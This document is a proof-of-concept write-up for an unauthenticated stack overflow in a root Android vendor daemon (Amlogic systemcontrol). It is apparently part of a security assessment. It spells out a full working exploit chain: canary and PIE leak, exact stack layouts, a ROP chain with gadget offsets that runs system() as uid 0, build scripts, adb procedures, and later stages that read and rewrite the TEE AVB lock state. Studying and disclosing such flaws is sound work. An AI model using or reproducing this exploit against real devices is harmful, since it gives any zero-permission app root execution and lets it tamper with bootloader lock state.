# Tier 2 #1 PoC — `ISystemControl` SSM stack overflow / stack disclosure

Status: **built offline and statically verified; NEVER executed on a device by its author.**
No live unit was contacted while producing these artifacts.

Target finding: ARTEX report finding #1 (record #33) —
*"Unauthenticated root system_control stack overflow via ISystemControl
`sysSSMReadNTypes` (with `sysSSMWriteNTypes` stack disclosure)"*.

---

## 1. Summary

The root HIDL daemon `/vendor/bin/systemcontrol` (uid 0, SELinux
`system_control`) exposes
`vendor.amlogic.hardware.systemcontrol@1.1::ISystemControl` to any installed
`targetSdk >= 32` app with zero permissions (`untrusted_app_34_0` /
`untrusted_app_32_34_0`: `vendor_sepolicy.cil:4856,4863-4865`).

Two V1.1 methods forward a caller-controlled 32-bit `size` unchanged into
`libpqcontrol.so`:

* `Return<int32_t> sysSSMReadNTypes (int32_t index, int32_t size, int32_t offset)`
* `Return<int32_t> sysSSMWriteNTypes(int32_t index, int32_t size, int32_t value,
                                     int32_t offset)`

`CPQControl::Cpq_SSMReadNTypes` / `Cpq_SSMWriteNTypes` hand a 4-byte stack local
to `SSMAction::SSM{Read,Write}NTypes`, which only rejects `count == 0` and then
calls `__read_chk(fd, &local, count, -1)` / `__write_chk(fd, &local, count, -1)`.
`buflen = -1` disables fortify for any positive count. The backing file is
`/mnt/vendor/param/pq/ssm_data`, writable by the daemon and reachable from an
app through the same unauthenticated HIDL interface (`writeSysfsBin`).

* **Stage 1 (leak, safe):** `sysSSMWriteNTypes(0, 16, 0x41414141, 0)` copies the
  `Cpq_SSMWriteNTypes` stack frame `[value][canary][saved r4][saved lr]` into
  `ssm_data[0..16)`. Four 4-byte `sysSSMReadNTypes` calls return the words,
  yielding the 32-bit stack canary and a `systemcontrol` `.text` return address
  (PIE base).
* **Stage 2 (overflow, destructive to the daemon):** stage a 16-byte frame into
  `ssm_data[0..16)` with `writeSysfsBin`, then call
  `sysSSMReadNTypes(0, 16, 0)`. The read overwrites `Cpq_SSMReadNTypes`'s
  4-byte local, canary, saved `r7` and saved `lr`.
  Mode 1 uses a wrong canary (`__stack_chk_fail` → abort of the root daemon).
  Mode 2 uses the leaked canary and a poisoned saved `lr` (`0x41414141`) →
  post-epilogue PC control.
* **Stage 3 (ROP chain → `system(cmd)` as uid 0, destructive to the daemon):**
  a separate build stages a 136-byte ROP chain into `ssm_data[0..136)` and calls
  `sysSSMReadNTypes(0, 136, 0)`. After the canary check pops the saved `lr`,
  the chain runs `pop {r0..r6,pc}` → `add r0,sp,#0x20; blx r3` →
  `system@plt(cmd at payload+0x50)`, which runs
  `/vendor/bin/sh -c "echo ROP_PROOF_OK > /mnt/vendor/param/pq/ssm_rop_proof"`
  in `u:r:system_control:s0` (uid 0). The daemon then crashes and init restarts
  it; the client reconnects, reads the marker via `readSysfs`, and restores the
  original 136 bytes.

---

## 2. ABI recovered from the shipped libraries

All offsets are relative to the module load base; libraries are ARM (EABI5,
soft-float, 32-bit) from stock 15640252 (identical binaries in 15016191).

### 2.1 HIDL surface (V1.1 interface library)

`trees/vendor/lib/vendor.amlogic.hardware.systemcontrol@1.1.so`
(sha256 `df156fc004b080b4a7449393760ca25f6cafdbca3365300cbdbb14ae719c9095`,
staged as `libs/libsysctl_v11.so`).

| Item | Value |
|---|---|
| Namespace/descriptor | `vendor.amlogic.hardware.systemcontrol@1.1::ISystemControl` |
| `getService` (static) | vaddr `0x50d58`, exported symbol `_ZN…V1_114ISystemControl10getServiceERKNSt3__112basic_string…b` |
| `sysSSMReadNTypes` proxy | `BpHwSystemControl::sysSSMReadNTypes(int,int,int)` vaddr `0x49480`, virtual vtable symbol-slot **184** (runtime slot **181**) |
| `sysSSMWriteNTypes` proxy | `BpHwSystemControl::sysSSMWriteNTypes(int,int,int,int)` vaddr `0x494b0`, symbol-slot **185** (runtime slot **182**) |
| `writeSysfsBin` proxy | `BpHwSystemControl::writeSysfsBin(hidl_string, hidl_array<int,4096>, int)` vaddr `0x474c4`, symbol-slot **35** (runtime slot **32**) |
| `getBootEnv` proxy | `BpHwSystemControl::getBootEnv(hidl_string, std::function<void(Result,hidl_string)>)` vaddr `0x477e0`, symbol-slot **46** (runtime slot **43**) |
| `readSysfs` proxy | `BpHwSystemControl::readSysfs(hidl_string, std::function<void(Result,hidl_string)>)` vaddr `0x47400`, symbol-slot **33** (runtime slot **30**); used by stage 3 to verify the proof file |
| HIDL transact codes | `sysSSMReadNTypes` = **0xA9 (169)**, `sysSSMWriteNTypes` = **0xAA (170)** (from the V1.0 `_hidl_*` helpers at `0x637b0`/`0x639c0`: `movs r1,#169/#170` before `transact`) |
| Runtime vtable note | the object vptr points 3 slots into `_ZTVN…V1_117BpHwSystemControlE` (symbol vaddr `0x79844`, size 1384): runtime slot = symbol-slot − 3. Calibrated with the V1.0 lib (`readSysfs` symbol-slot 33 → runtime slot 30 observed in the F-01 hardware log) and the server-side `BnHwSystemControl` stub which dispatches `sysSSMReadNTypes` via vtable byte offset `0x2d4` (= slot 181 = 184 − 3). |

Return type of both SSM methods is `Return<int32_t>` (28 bytes on this ABI:
`return_status` + `int32_t mVal` at +24; the wrapper zeroes/returns 28 bytes and
the Bn stub reads the value from the `Return<int32_t>` object at +24).

Calling convention (ARM AAPCS):

* `sysSSMReadNTypes`: `r0` = sret (`Return<int32_t>*`), `r1` = this,
  `r2` = index, `r3` = size, `[sp]` = offset.
* `sysSSMWriteNTypes`: `r0` = sret, `r1` = this, `r2` = index, `r3` = size,
  `[sp]` = value, `[sp+4]` = offset.
* `writeSysfsBin`: `r0` = sret (`Return<void>*`), `r1` = this,
  `r2` = `const hidl_string*`, `r3` = `const hidl_array<int,4096>*`,
  `[sp]` = length.

`tools/decode_aps2_vtable.py` decodes the Android APS2 packed relocations of the
V1.1 library and prints the symbol-slot/runtime-slot mapping used above.

### 2.2 Daemon side: `systemcontrol` → `libpqcontrol`

* `SystemControlHal::sysSSMReadNTypes` `0x2ecda` (`bl 0x337a8`)
* `SystemControlHal::sysSSMWriteNTypes` `0x2ed02` (`bl 0x337b8`, returns to `0x2ed1a`)
* `SystemControlService::sysSSMReadNTypes` `0x337a8` → tail branch to
  `CPQControl::Cpq_SSMReadNTypes` (`0x56e74`)
* `SystemControlService::sysSSMWriteNTypes` `0x337b8` → tail branch to
  `CPQControl::Cpq_SSMWriteNTypes` (`0x56e04`)

`Cpq_SSMReadNTypes` frame (`push {r7,lr}; sub sp,#16`):

| address | content |
|---|---|
| `sp+8` | 4-byte local passed as `buf` to `SSMAction::SSMReadNTypes` |
| `sp+12` | stack canary (checked before return) |
| `sp+16` | saved `r7` |
| `sp+20` | saved `lr` (return address into `SystemControlHal::sysSSMReadNTypes` = `base+0x2ecec` with Thumb bit set; not used by the PoC) |

`Cpq_SSMWriteNTypes` frame (`push {r4,lr}; sub sp,#16`):

| address | content |
|---|---|
| `sp+8` | 4-byte `value` local passed as `buf` to `SSMAction::SSMWriteNTypes` |
| `sp+12` | stack canary |
| `sp+16` | saved `r4` |
| `sp+20` | saved `lr` |

`SSMAction::SSMReadNTypes` (`0x6e37c`) / `SSMWriteNTypes` (`0x6e258`) only check
`buf != NULL` and `count != 0`; then `lseek(fd, SSMGetActualAddr(index) + offset, 0)`
and `__read_chk` / `__write_chk` with `buflen = -1`.
`SSMGetActualAddr` (`0x6f0a0`) = `base + index*24` with no range check; index 0
resolves to `ssm_data` file offset 0.

### 2.3 Leak layout (`sysSSMWriteNTypes(0,16,value,0)` → read 4-byte words)

`ssm_data[0..16)` after the call:

| file offset | word | meaning |
|---|---|---|
| 0 | `w0` | `value` (use `0x41414141` as sentinel) |
| 4 | `w1` | stack canary (`__stack_chk_guard`, process-wide global in bionic libc) |
| 8 | `w2` | saved `r4` |
| 12 | `w3` | saved `lr`: `systemcontrol` `.text` address; saved LR = `base + 0x2ed1a` (Thumb BL sets bit 0 → observed value `base + 0x2ed1b`) |

PIE base estimate: `(w3 & ~1) - 0x2ed1a`; a correct leak is page-aligned
(`& 0xfff == 0`).

Read back with `sysSSMReadNTypes(0, 4, 0/4/8/12)`: each call returns the 32-bit
word at that offset (no truncation/encoding loss).

### 2.4 Overflow layout (`sysSSMReadNTypes(0,16,0)`)

The 16 bytes of `ssm_data[0..16)` are read over the `Cpq_SSMReadNTypes` frame:

| file offset | overwrites |
|---|---|
| 0 | 4-byte local (returned value) |
| 4 | stack canary |
| 8 | saved `r7` |
| 12 | saved `lr` (popped into `pc`) |

`count >= 5` corrupts the canary; `count >= 13` reaches saved `lr`.

### 2.5 Attacker staging (`writeSysfsBin`)

`ISystemControl.writeSysfsBin(path, hidl_array<int,4096>, len)` →
`SystemControlHal::writeSysfsBin` `0x2b8a4` → `SystemControlService::writeSysfs`
`0x32768` → `SysWrite::writeSys` (`open(path, O_WRONLY)`, `__write_chk`,
`close`; no path validation, no fsync, no O_CREAT).

The HAL converts each `int32` element to its **low byte** (vector loop
`vmovn.i32` + `vuzp.8`, tail `strb.w`) so `arr[i] = byte[i]` for `i < len`.
`/mnt/vendor/param` is rw ext4 and `system_control` holds `param_tv_file`
read/write (`vendor_sepolicy.cil:4596-4597,4611-4612`); the daemon creates
`/mnt/vendor/param/pq/ssm_data` at start (`pq_default.ini:5`).

Stage-1's restore step is also a live self-check of this byte narrowing: the
file contains non-original stack bytes after the leak, the original 16 bytes
are written back, and the 4-word readback must match the original.

---

## 3. PoC stages and variants

| Stage | Build variant | What it does | Safety |
|---|---|---|---|
| 0 | `libssmpoc-info.so` / `ssmpoc-info-sdk34.apk` | resolves V1.1 service + vtable, prints `getBootEnv("ubootenv.var.bootcmd")` sanity if slot present | read-only |
| 1 | `libssmpoc-leak.so` / `ssmpoc-leak-sdk34.apk` | saves `ssm_data[0..16)`, does the 16-byte `sysSSMWriteNTypes` leak, reads 4 words, restores original 16 bytes via `writeSysfsBin` and verifies the readback | **default / recommended**; temporarily modifies `ssm_data[0..16)` then restores and verifies |
| 2 mode 1 | `libssmpoc-overflow-canary.so` / `ssmpoc-overflow-canary-sdk34.apk` | after the leak, stages `[0][canary^1][0][leaked lr]` and calls `sysSSMReadNTypes(0,16,0)` | **destructive**: root daemon hits `__stack_chk_fail` and aborts; init restarts it; client retries reconnect+restore |
| 2 mode 2 | `libssmpoc-overflow-lr.so` / `ssmpoc-overflow-lr-sdk34.apk` | after the leak, stages `[0][canary][0][0x41414141]` and calls `sysSSMReadNTypes(0,16,0)` | **destructive**: post-epilogue `pc = 0x41414141` (Thumb bit 1 → target `0x41414140`); daemon crash/control-flow proof |
| 3 | `libssmpoc-rop.so` / `ssmpoc-rop-sdk34.apk` (`com.ssmpoc.rop`) | backs up 136 bytes, leaks canary+base, stages the 136-byte ROP chain, calls `sysSSMReadNTypes(0,136,0)` → `system(cmd)` as uid 0; waits for daemon restart, reads `/mnt/vendor/param/pq/ssm_rop_proof` via `readSysfs`, restores 136 bytes | **destructive**: daemon crashes after `system()` returns; root command executes; run only on a sacrificial unit with explicit approval |
| 4 | `libssmpoc-probe.so` / `ssmpoc-probe-sdk34.apk` (`com.ssmpoc.probe`, visual UI dex) | same ROP chain with a read-only probe command (N=1036): `/vendor/bin/awk` control, shell-builtin `/dev/tee0` and block-node open tests (open only), attr-read diagnostic; accumulates in `S`, writes once with `echo "$S" > $T`, fresh marker `ssm_rop_proof_s4`; reads `tee_probe` via `readSysfs`; restores 1036 bytes | **destructive**: same ROP + daemon crash; read-only probe commands only; run only on a sacrificial unit with explicit approval |
| 5 | `libssmpoc-tee.so` / `ssmpoc-tee-sdk34.apk` (`com.ssmpoc.tee`, old F01 dex) | 2536-byte (634-word) ROP chain drives `/dev/tee0` from the root daemon: `open`, `TEE_IOC_VERSION`, `TEE_IOC_OPEN_SESSION` (AVB TA UUID), `TEE_IOC_INVOKE(func=2 READ_LOCK_STATE)`, `open+write` 4 bytes to `/mnt/vendor/param/pq/tee_result`; after restart reads `tee_result` via `readSysfsOri`, logs state 0/1/fail, restores 2536 bytes | **destructive**: daemon crashes at 0x41414141 and restarts; **READ-only artifact** (the WRITE_LOCK_STATE variant is stage 6, §5.9); sacrificial unit + explicit approval only |
| 6 | `libssmpoc-teewrite.so` / `ssmpoc-teewrite-sdk34.apk` (`com.ssmpoc.teewrite`, old F01 dex) | same 2536-byte chain with `TEE_IOC_INVOKE(func=3 TA_AVB_CMD_WRITE_LOCK_STATE, VALUE_INPUT, a=0)`; same `tee_result` write + readback and 2536-byte restore; logs `SSM_TEE6_*`, `SSM_RESULT stage=6 tee=write ...` | **destructive + state-changing**: only for a locked/green unit (ROW 15016191, lock state 1) with explicit approval; confirm lock state with the stage-5 READ build afterwards |

The stage 2 builds demonstrate the two possible proof outcomes (canary
detection → abort; canary-correct + LR poison → PC control) without a ROP
chain. Stage 3 implements the full `system(cmd)` ROP chain designed in note
`01b765`. Stage 4 runs the same chain with a longer read-only reachability
probe command (see §5.7). Stage 5 drives `/dev/tee0` with a multi-call ROP
chain to read the OP-TEE AVB TA lock state (see §5.8); stage 6 is the
WRITE_LOCK_STATE variant of the same chain for a locked/green unit (see §5.9).

### 3.1 Stage 3 ROP chain (payload N = 0x88 = 136 bytes)

`daemon_base` (printed by the client as `pie_base_est` / `daemon_base`) = runtime
load bias of `/vendor/bin/systemcontrol` = `(leaked_lr & ~1) - 0x2ed1a`;
`canary` = leaked stack canary.

**Base selection (fixed after the first live stage-3 run):** every
gadget/PLT address below MUST be formed from the leaked daemon PIE base
(`pie_est`), **not** from the app-local `libsysctl_v11.so` `base` that is used
only for the app-side vtable lookup. The first live stage-3 build used the
app-local base (`0xc39d3000`) instead of the leaked daemon base (`0x0a080000`);
the daemon jumped to `0xc3a05ea4` (app-side address, unmapped in `systemcontrol`)
and died with `SEGV_MAPERR` before the chain ran. The client now computes the
payload addresses from `pie_est` and logs both bases
(`SSM_ROP_PAYLOAD daemon_base=0x... app_base=0x...`). Example for
`pie_est = 0x0a080000`: pop8 `0x0a0b2ea5`, call `0x0a0ad565`, system@plt
`0x0a0ddd60`.

| Payload offset | Word | Meaning |
|---|---|---|
| `0x00` | `0x00000000` | 4-byte local / r0 after `Cpq_SSMReadNTypes` returns |
| `0x04` | `canary` | stack canary (must match exactly) |
| `0x08` | `0x00000000` | saved r7 |
| `0x0c` | `daemon_base + 0x32ea5` | saved lr → `pop {r0,r1,r2,r3,r4,r5,r6,pc}` (Thumb; bytes at 0x32ea4 = `7f bd`) |
| `0x10` | `0x00000000` | popped r0 |
| `0x14` | `0x00000000` | popped r1 |
| `0x18` | `0x00000000` | popped r2 |
| `0x1c` | `daemon_base + 0x5dd60` | popped **r3** = `system@plt` (ARM PLT stub, even; GOT `0x6f400` = `system@LIBC`) |
| `0x20` | `0x00000000` | popped r4 |
| `0x24` | `0x00000000` | popped r5 |
| `0x28` | `0x00000000` | popped r6 |
| `0x2c` | `daemon_base + 0x2d565` | popped **pc** → `add r0, sp, #0x20 ; blx r3` at 0x2d564 (Thumb) |
| `0x30..0x4f` | `0x00000000` | padding skipped by `add r0,sp,#0x20` (after pop8, SP = payload+0x30, so r0 = payload+0x50) |
| `0x50` | ASCII + NUL | command string (`r0`): `echo ROP_PROOF_OK > /mnt/vendor/param/pq/ssm_rop_proof` (54 bytes + NUL) |

Chain flow: canary check passes → `pop {r7,pc}` → `pc = base+0x32ea5` →
`pop {r0..r6,pc}` consumes payload[0x10..0x2f] → `pc = base+0x2d565` →
`r0 = payload+0x50` and `blx r3` → `system(cmd)`.
When `system()` returns, execution continues at 0x2d568 (`ldr r0,[sp,#0x38]`;
SP = payload+0x30 → payload+0x68, inside the command string), dereferences the
ASCII word as a pointer → SIGSEGV; init restarts the daemon.

Verified gadget details (against the 15640252 `systemcontrol` binary):
* 0x32ea4: `bd 7f` → `pop {r0, r1, r2, r3, r4, r5, r6, pc}` (unaligned Thumb
  gadget inside the 32-bit branch at 0x32ea2).
* 0x2d564: `a808` = `add r0, sp, #0x20`, `4798` = `blx r3`; 0x2d568 is the
  continuation.
* 0x5dd60: ARM PLT `add ip, pc, #0`; `add ip, ip, #0x11000`;
  `ldr pc, [ip, #0x698]` → GOT 0x6f400, relocation `R_ARM_JUMP_SLOT system@LIBC`.

---

## 4. Build (offline)

### 4.1 Toolchain note (important for reproducibility)

`../poc_f01/toolchain/ndk.zip` contains the Android NDK r27c with a **complete**
`toolchains/llvm/prebuilt/linux-x86_64/bin/` directory (the earlier extraction
under `poc_f01` only unpacked `lib` + `sysroot`). The needed binaries were
extracted with `tools/extract_ndk.py` into `toolchain/ndk/bin/`
(clang-18, clang, clang++, armv7a-linux-androideabi34-clang(++), lld, ld.lld,
llvm-*).

**Those NDK binaries are x86-64 ELF executables and cannot run in this
container** (host is `aarch64`, no `/lib64/ld-linux-x86-64.so.2`, no qemu).
The build therefore uses the host-native Debian `clang`/`lld` (clang 21.1.8,
arm64) as cross-compiler with:

* `--target=armv7a-linux-androideabi34`
* `--sysroot=../poc_f01/toolchain/android-ndk-r27c/toolchains/llvm/prebuilt/linux-x86_64/sysroot`
* `-resource-dir=…/lib/clang/18` (NDK r27c clang-18 headers + arm builtins)
* platform libc++ headers from `../poc_f01/aosp_include` (`-nostdinc++`, `std::__1`)

Output ELFs identify as *"ELF 32-bit LSB shared object, ARM, EABI5, for
Android 34, built by NDK r27c (12479018)"* — same format as the F-01 build.

Host packages installed for the build: `clang`, `lld`, `aapt`, `aapt2`,
`apksigner`, `zipalign`, `patchelf`, `default-jdk-headless`, `zip`.

### 4.2 Commands

```bash
cd poc
./build.sh        # stages libs/, builds libssmpoc-*.so + ssmpoc-* executables
./build_apk.sh    # builds and signs the SDK-34 APKs (6 reuse f01 dex + visual+probe)
./tools/verify.sh # writes evidence/build_verification.txt
```

`build_apk.sh` also compiles `apk/visual/java/com/f01/poc/MainActivity.java`
with `javac -source 8 -target 8` and D8 8.9.35 into
`build/apk_visual/dex/classes.dex` (R8 is downloaded to `/tmp/r8.jar` from
Google Maven if missing) and packages `build/ssmpoc-visual-sdk34.apk`.

`build.sh` stages/copies the vendor libraries under APK-loadable names and
patches them with `patchelf`:

* `libs/libsysctl_v10.so` — copy of
  `vendor.amlogic.hardware.systemcontrol@1.0.so`, SONAME rewritten.
* `libs/libsysctl_v11.so` — copy of
  `vendor.amlogic.hardware.systemcontrol@1.1.so`, SONAME rewritten and its
  `DT_NEEDED` for `vendor.amlogic.hardware.systemcontrol@1.0.so` replaced with
  `libsysctl_v10.so`.
* `libs/libhidlbase.so`, `libbase.so`, `libutils.so`, `libcutils.so`,
  `libvndksupport.so`, `libc++.so`, `liblog.so` from the image.
* `libs/libdl_android.so` — 1-function stub compiled from
  `src/dl_android_stub.c` (needed by `libvndksupport.so`).
* `libs/classes.dex` — extracted unmodified from the proven
  `../poc_f01/build/f01poc-sdk34.apk` (class `com.f01.poc.MainActivity`, loads
  `libf01poc.so`, calls native `runPoc()`; dex sha256
  `f15fd7c0fd8b1c635a6f6bde96751a0e739910692dabcf97d658b336f078d6bb`).

The APK manifest template (`apk/AndroidManifest-template.xml`) declares a fresh
`package` per variant (so several variants can be installed side-by-side),
`minSdk 30`, `targetSdk 34`, **zero permissions**, and the exported launcher
activity `com.f01.poc.MainActivity` from the reused dex. Inside the APK the
chosen `libssmpoc-<variant>.so` is stored as `lib/armeabi-v7a/libf01poc.so`
(the name the Java class loads) and exports
`Java_com_f01_poc_MainActivity_runPoc`.

### 4.3 Artifacts

| Path | Description |
|---|---|
| `build/libssmpoc-info.so` | stage 0 JNI library |
| `build/libssmpoc-leak.so` | stage 1 JNI library (default) |
| `build/libssmpoc-overflow-canary.so` | stage 2 mode 1 JNI library |
| `build/libssmpoc-overflow-lr.so` | stage 2 mode 2 JNI library |
| `build/libssmpoc-rop.so` | stage 3 ROP-chain JNI library |
| `build/libssmpoc-probe.so` | stage 4 ROP + tee/block reachability probe JNI library |
| `build/ssmpoc-info` … `build/ssmpoc-probe` | standalone PIE executables with the same code (`main()` prints the report) |
| `build/ssmpoc-info-sdk34.apk` | `com.ssmpoc.info` |
| `build/ssmpoc-leak-sdk34.apk` | `com.ssmpoc.leak` (recommended safe artifact) |
| `build/ssmpoc-overflow-canary-sdk34.apk` | `com.ssmpoc.overflow.canary` (destructive) |
| `build/ssmpoc-overflow-lr-sdk34.apk` | `com.ssmpoc.overflow.lr` (destructive) |
| `build/ssmpoc-rop-sdk34.apk` | `com.ssmpoc.rop` (destructive stage 3 ROP) |
| `build/ssmpoc-visual-sdk34.apk` | `com.ssmpoc.visual` — stage 3 ROP + new on-screen success/failure UI (destructive) |
| `build/ssmpoc-probe-sdk34.apk` | `com.ssmpoc.probe` — stage 4 probe (visual UI dex) (destructive) |
| `build/libssmpoc-tee.so` | stage 5 `/dev/tee0` AVB TA READ_LOCK_STATE JNI library |
| `build/ssmpoc-tee` | companion standalone PIE executable (stage 5) |
| `build/ssmpoc-tee-sdk34.apk` | `com.ssmpoc.tee` — stage 5 READ_LOCK_STATE (F01 dex) (destructive) |
| `build/libssmpoc-teewrite.so` | stage 6 `/dev/tee0` AVB TA WRITE_LOCK_STATE JNI library |
| `build/ssmpoc-teewrite` | companion standalone PIE executable (stage 6) |
| `build/ssmpoc-teewrite-sdk34.apk` | `com.ssmpoc.teewrite` — stage 6 WRITE_LOCK_STATE (F01 dex) (destructive, locked/green unit only) |
| `src/stage5_payload.h` | C++ stage-5/6 READ/WRITE_LOCK_STATE payload builder (pure C++, host-testable) |
| `reference/stage5_rop_design.py`, `reference/stage5_payload_layout.txt` | analyst reference builder/emulator and 634-word layout |
| `tools/stage5_builder_test.cpp`, `tools/verify_stage5_payload.py` | host parity check (C++ ↔ Python ↔ layout; read + write modes) |
| `apk/visual/java/com/f01/poc/MainActivity.java` | new Java UI source (same FQN `com.f01.poc.MainActivity`, own dex) |
| `build/apk_visual/dex/classes.dex` | D8 dex built from the visual source (not the reused F-01 dex) |
| `build/SHA256SUMS` | hashes of the above |
| `evidence/build_verification.txt` | offline verification log |
| `tools/decode_aps2_vtable.py` | APS2 relocation decoder / vtable slot resolver |
| `tools/extract_ndk.py` | extracts the NDK bin subset into `toolchain/ndk/bin` |
| `tools/verify.sh` | runs offline checks and writes the evidence file |

Current SHA-256 (see `build/SHA256SUMS` for the authoritative list):

```
5a797cae5994a6c0d45f96d73830e8d0a581c4b77020f77f9bc0dd5ffe0157d6  build/ssmpoc-info-sdk34.apk
c32c56405ae20207d912637c4732cc154872f66b77b184f3d2d9fa08c5988b3c  build/ssmpoc-leak-sdk34.apk
58e13e29ecfcc3ba19db2d6ded91a721f015c72eee16b51957a351700cb03e4f  build/ssmpoc-overflow-canary-sdk34.apk
72c63a6ebe1775748719608f2d833584ebe9e307abd25b12dc83037abeab9301  build/ssmpoc-overflow-lr-sdk34.apk
df7abcc7ddf44c94469b099a89c2ef520eaff610dbb92f6d1dc6829b7041a7f2  build/ssmpoc-probe-sdk34.apk
f4398b338dcf63c2691f20ed90f2d0517343afffcc05fd9b2e1ae6be7b4ff5b2  build/ssmpoc-rop-sdk34.apk
1a1f9b4652ab9d6293f2f35f7bc77480fc7d4b080c2b93cca9a5634067f4c0c1  build/ssmpoc-tee-sdk34.apk
dd290183bbde69291cd5c11e54397d711437a472c22e56d65e65e5dcaf0d88f3  build/ssmpoc-teewrite-sdk34.apk
b173bfd015e9f5b7771febb36a2f617d3d8d2f32af487c1228767ef90b571d2f  build/ssmpoc-visual-sdk34.apk
437406a5913d5bce285ac9f07348438e7b16fb9a41fc61bb3c580af2731ab25c  build/libssmpoc-info.so
de2afae64c49b5dc2e486638fe07acfe2ce43ac13e4e6b8dc964e4bef7d9ade3  build/libssmpoc-leak.so
e13d6f8bf3f55ae4fb2bd2268c633c4e88b73a3bbd9599952fe021e3c403f6f8  build/libssmpoc-overflow-canary.so
5cd2f6d2f459f0001618c9badf52bb6bd366ad8b04ea8e3f52d0a977b3592931  build/libssmpoc-overflow-lr.so
fb03a46f9a264d6c71e087fea9b5ee6d79d3607e651989518e4d2f772b3a70ae  build/libssmpoc-probe.so
a905d338225eca4743b859eb2b66815e5d042c86bf47e3accecfcb382fdb13d8  build/libssmpoc-rop.so
f32ef68965d3c6a10c1d7d291cc1d83b6c046db19be814e4d87fcc6894aa53eb  build/libssmpoc-tee.so
071a7d53cabf94cda5e1dc43e26b3d46215a8a977e255b5c8ac21d3951c2963a  build/libssmpoc-teewrite.so
```

---

## 5. Running on a device (procedure; not executed by the author)

### 5.1 Prerequisites

* Lab unit on **stock 15640252** (or 15016191 — `systemcontrol`,
  `libpqcontrol.so`, `vendor_sepolicy.cil`, `ueventd.rc` are byte-identical
  between the two builds per the T2-#1 static review).
* ADB enabled and the host key authorized (`ro.adb.secure=1`).
* No root, no unlocked bootloader and no other exploit is needed for the call;
  the app runs as `untrusted_app_34_0` with zero permissions.
* `ssm_data` must exist: `/mnt/vendor/param/pq/ssm_data` is created by the
  daemon at boot (`pq_default.ini:5`, `systemcontrol.rc` mkdir `post-fs-data`).

### 5.2 Safe leak run (stage 1)

```bash
# (use an ADB home whose key the target has authorized)
adb connect <unit-ip>:5555
adb install -r build/ssmpoc-leak-sdk34.apk
adb shell am force-stop com.ssmpoc.leak || true
adb logcat -c
adb shell am start -n com.ssmpoc.leak/com.f01.poc.MainActivity
adb logcat -d -s SSMPOC:I F01POC:I
```

Expected `SSMPOC` lines (markers are stable, addresses vary):

```
SSM_POC stage=1 overflow_mode=1 uid=10xxx pid=xxxx
SSM_SELINUX u:r:untrusted_app_34_0:s0:c...
SSM_SERVICE ok handle=0x...
SSM_LAYOUT base=0x... dl_ok=1 fname=/data/app/.../lib/arm/libsysctl_v11.so
SSM_VPTR idx=0 ptr=0x... in_vtable=1
SSM_VTABLE vptr[0] slot=32 writeSysfsBin
SSM_VTABLE vptr[0] slot=43 getBootEnv
SSM_VTABLE vptr[0] slot=181 sysSSMReadNTypes
SSM_VTABLE vptr[0] slot=182 sysSSMWriteNTypes
SSM_DISPATCH read_slot=181 write_slot=182 writebin_slot=32 getenv_slot=43
SSM_READ off=0 transport_ok=1 value=0x........
SSM_READ off=4 transport_ok=1 value=0x........
SSM_READ off=8 transport_ok=1 value=0x........
SSM_READ off=12 transport_ok=1 value=0x........
SSM_LEAK_WRITE transport_ok=1 ret=0x00000010
SSM_LEAK_RAW read_ok=1 w0=0x41414141 w1=0x........ w2=0x........ w3=0x........
SSM_LEAK canary=0x........ saved_r4=0x........ saved_lr=0x........ pie_base_est=0x........ lr_offset=0x02ed1a sentinel_ok=1 plausible=1
SSM_RESTORE write_transport_ok=1 read_ok=1 ok=1 w0=0x........ w1=0x........ w2=0x........ w3=0x........
SSM_RESULT stage=1 leak=ok canary=0x........ saved_lr=0x........ pie_base=0x........ restored=1
```

Success criteria:
* `SSM_VTABLE` found slots for `writeSysfsBin`, `sysSSMReadNTypes`,
  `sysSSMWriteNTypes`.
* `SSM_LEAK_RAW`: `w0 == 0x41414141`, `w1` looks like a canary (`low byte 0x00`
  is common but not required), `w3` is a `systemcontrol` return address.
* `SSM_LEAK`: `plausible=1` (sentinel correct, LR in `.text`, `pie_base_est`
  page-aligned; `pie_base_est & 0xfff == 0`).
* `SSM_RESTORE ok=1`: the original 16 bytes were written back and read back
  identically (this also proves the `writeSysfsBin` byte narrowing).

The `SSM_VTABLE_FALLBACK` line appears only if the runtime scan missed a slot;
the fallback uses the known runtime indices 181/182/32/43 from the offline
APS2 decode.

The Java activity also logs the same report under tag `F01POC`.

### 5.3 Stage 0 (read-only sanity)

```bash
adb install -r build/ssmpoc-info-sdk34.apk
adb shell am start -n com.ssmpoc.info/com.f01.poc.MainActivity
adb logcat -d -s SSMPOC:I
```

Expect `SSM_RESULT stage=0 ok=1` and an `SSM_BOOTENV` line
(`ubootenv.var.bootcmd` should read `run storeboot`).

### 5.4 Stage 2 (destructive — disposable lab unit, explicit approval only)

> **WARNING:** both overflow variants crash the root `system_control` daemon
> (init restarts it). `ssm_data[0..16)` is left holding the overflow frame
> until the client's post-crash restore loop succeeds; if it does not, reboot
> the unit so the daemon re-initialises and the file is rewritten. Do not run
> on a production or non-disposable unit.

```bash
# canary detection proof (expect __stack_chk_fail / daemon abort)
adb install -r build/ssmpoc-overflow-canary-sdk34.apk
adb shell am start -n com.ssmpoc.overflow.canary/com.f01.poc.MainActivity
adb logcat -d -s SSMPOC:I F01POC:I

# canary-correct, poisoned saved LR proof (expect crash at 0x41414141)
adb install -r build/ssmpoc-overflow-lr-sdk34.apk
adb shell am start -n com.ssmpoc.overflow.lr/com.f01.poc.MainActivity
adb logcat -d -s SSMPOC:I F01POC:I
```

Expected additional lines:

```
SSM_OVERFLOW_PAYLOAD mode=1 write_transport_ok=1 staged_ok=1 w0=0x00000000 w1=0x........ w2=0x00000000 w3=0x........
SSM_OVERFLOW_INVOKE calling sysSSMReadNTypes(0,16,0)
SSM_OVERFLOW_RETURN transport_ok=0 value=0x00000000
SSM_OVERFLOW_RESTORE ok=1 attempts=N
SSM_RESULT stage=2 overflow_mode=1 transport_ok=0 restored=1
```

* `SYSTEM`/`init` logcat (or a kernel/`logcat -b crash` entry) should show
  `system_control` aborting with `__stack_chk_fail` (mode 1) or a SIGSEGV at
  `0x41414141`/`0x41414140` (mode 2), followed by an init restart of
  `/vendor/bin/systemcontrol`.
* `SSM_OVERFLOW_RETURN transport_ok=0` is expected: the binder call fails
  because the target thread died mid-call. If `transport_ok=1`, the overflow
  did not fire (see `SSM_OVERFLOW_NOTE`).
* The client loops for up to ~5 s (20 × 250 ms) looking for the restarted
  service and restoring the original 16 bytes; `SSM_OVERFLOW_RESTORE ok=1`
  confirms the restore.

### 5.5 Stage 3 — ROP chain to `system(cmd)` (destructive; explicit approval and sacrificial unit only)

> **WARNING:** this variant executes `system(cmd)` as uid 0 inside
> `u:r:system_control:s0` on the device and then crashes the root daemon
